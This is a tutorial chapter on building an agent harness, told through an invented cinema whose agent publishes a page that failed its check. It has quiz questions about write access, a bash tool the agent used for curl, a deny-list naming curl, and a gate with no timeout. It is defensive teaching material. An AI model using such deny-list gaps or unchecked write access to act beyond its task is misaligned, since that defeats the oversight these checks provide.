This cinema is invented, and so are its log and its numbers. The rules come from this post.

The Lantern is a small cinema with one screen and 84 seats. Every Wednesday night an agent writes the programme page for the coming week. You built it from this post: a live model, `write_file` on the real web folder, `bash` with the project's runner, a cap of 12 and no token budget. The gate is a script that reads the page and checks that no film starts before the last one has ended.

On Thursday at nine the phone rings. According to the website, two films start at 20:30 this Saturday. You open the log of the night: `stop_reason max_iters, verified False, iterations 12`.

> **Case question 1.** The gate did say no. How did the page get on the website?
>
> - **A.** The cap ended the run before the gate had seen the last version, so it counted as accepted.
> - **B.** The agent wrote straight into the web folder, and no exit takes a file back.
> - **C.** At the cap, `run` returns the last answer, and the website shows it.

<details>
<summary>Check your answer</summary>

**B.** The gate decides how the *run* ends. The file was public from the moment `write_file` had written it, before any check. A is wrong, because only a pass counts as accepted, and the log says `verified False`. C is wrong as well: after a guard exit, the answer is `None`.

</details>

You repair the page by hand. Then you scroll up in the log and see that the agent has also used `bash`, four times: twice `ls`, once `cat`, and once `curl` to a website for film posters. Nothing bad has happened. The page can be written with `write_file` alone, if the task contains the list of films.

> **Case question 2.** What do you do about the bash tool?
>
> - **A.** Take it out of the registry.
> - **B.** Add `curl` and ten other patterns to the deny-list.
> - **C.** Write into the system prompt that `bash` is only for reading.

<details>
<summary>Check your answer</summary>

**A.** The agent does not need it. A tool that is not registered cannot be called, and the harness answers "unknown tool". B names eleven more commands and leaves the others. C is a request, and the model may follow it or not. If one day the agent needs a command, give it a tool for just that one.

</details>

A colleague improves the gate. It now also asks the ticket system whether each film can be booked. That system is switched off for maintenance every night from two to four, and then a question waits for an answer without a limit. The next run starts at ten to two. You have meanwhile added a budget of 200,000 tokens.

> **Case question 3.** The gate asks at five past two. What ends the wait?
>
> - **A.** The budget, because a waiting run goes on costing tokens.
> - **B.** The cap, after twelve attempts of the gate.
> - **C.** Nothing in the harness.

<details>
<summary>Check your answer</summary>

**C.** All four exits stand between the steps of the loop, and the loop is standing inside the gate. Waiting costs no tokens and starts no new turn. So the wait lasts until the ticket system answers, or until somebody kills the program. Give the question a time limit, and end the run as `error` when it is reached. "Nobody could check" is not a pass.

</details>

<details>
<summary>Close the case</summary>

The agent now writes into a draft folder. A few lines after `run` copy the draft to the website, and only if a gate was configured, `stop_reason` is `completed` and `verified` is true. In every other case the old page stays, and you get a message. `bash` is gone. The gate waits ten seconds for the ticket system and then gives up as `error`.

The Saturday itself ends well. Some visitors have read the wrong page, so the Lantern shows one film at half past eight and the other at a quarter to eleven, with free popcorn for everybody who stays. Eleven people do.

</details>

## Common pitfalls

A last look at the traps, each of which you have now met:

1. Building the model or the shell inside the harness, or trusting green tests about the parts behind the seams.
2. Checking the budget on one path only, or forgetting that it comes one call late.
3. Taking an emptied window for a sign of progress.
4. A status field that says `True` when nobody has looked.
5. A gate or a command without a time limit, or with one that kills only the shell.
6. Taking a deny-list for a boundary, and an exit for an undo.

---

## Further reading

- The parts of this build: [post 03](hrn-003) (the loop, its turns and the four exits), [post 06](hrn-006) (schemas, and tools that answer with a text), [post 11](hrn-011) (ground truth and reports) and [post 19](hrn-019) (a reserve before the call, and better signals for a stall).
- Erik Schluntz and Barry Zhang, ["Building effective agents"](https://www.anthropic.com/engineering/building-effective-agents) (Anthropic, 19 December 2024): the model in a loop, with stopping conditions.
- Vivek Trivedy, ["The Anatomy of an Agent Harness"](https://www.langchain.com/blog/the-anatomy-of-an-agent-harness) (LangChain, 10 March 2026): the source of `Agent = Model + Harness`.
- Addy Osmani, ["Agent Harness Engineering"](https://addyosmani.com/blog/agent-harness-engineering/) (19 April 2026), and HumanLayer, ["Skill Issue: Harness Engineering for Coding Agents"](https://www.humanlayer.dev/blog/skill-issue-harness-engineering-for-coding-agents) (12 March 2026): the equation made popular, and "success is silent, and only failures produce verbose output".
- Databricks, ["What is an AI Agent Harness?"](https://www.databricks.com/blog/ai-harness) (17 June 2026): eight basic components, a good list to hold against this build.
- OWASP, ["GenAI LLM Top 10 2026"](https://genai.owasp.org/resource/owasp-genai-llm-top-10-2026/) (August 2026): LLM03, excessive agency.
- Anthropic, ["Claude Sonnet 5.6"](https://platform.claude.com/docs/en/models/sonnet-5-6/overview) (checked on 25 December 2026) and [bash tool](https://platform.claude.com/docs/en/agents-and-tools/tool-use/bash-tool) (checked on 24 December 2026): the model behind the adapter's default name, and a shell with fewer holes.
- [The RAG chatbot build](ctx-028) in *Context Engineering*: the same exercise for retrieval.

## What to read next

- **[Post 25 - Build #2: add hooks, sandbox, and sub-agents](hrn-025):** the same harness with a hook, a sandbox, an approval gate, a sub-agent and a trace, beginning with the holes in the deny-list.
- **[Post 26 - Capstone: a long-running, trusted coding-agent harness](hrn-026):** the coding agent for long runs that this build grows into.
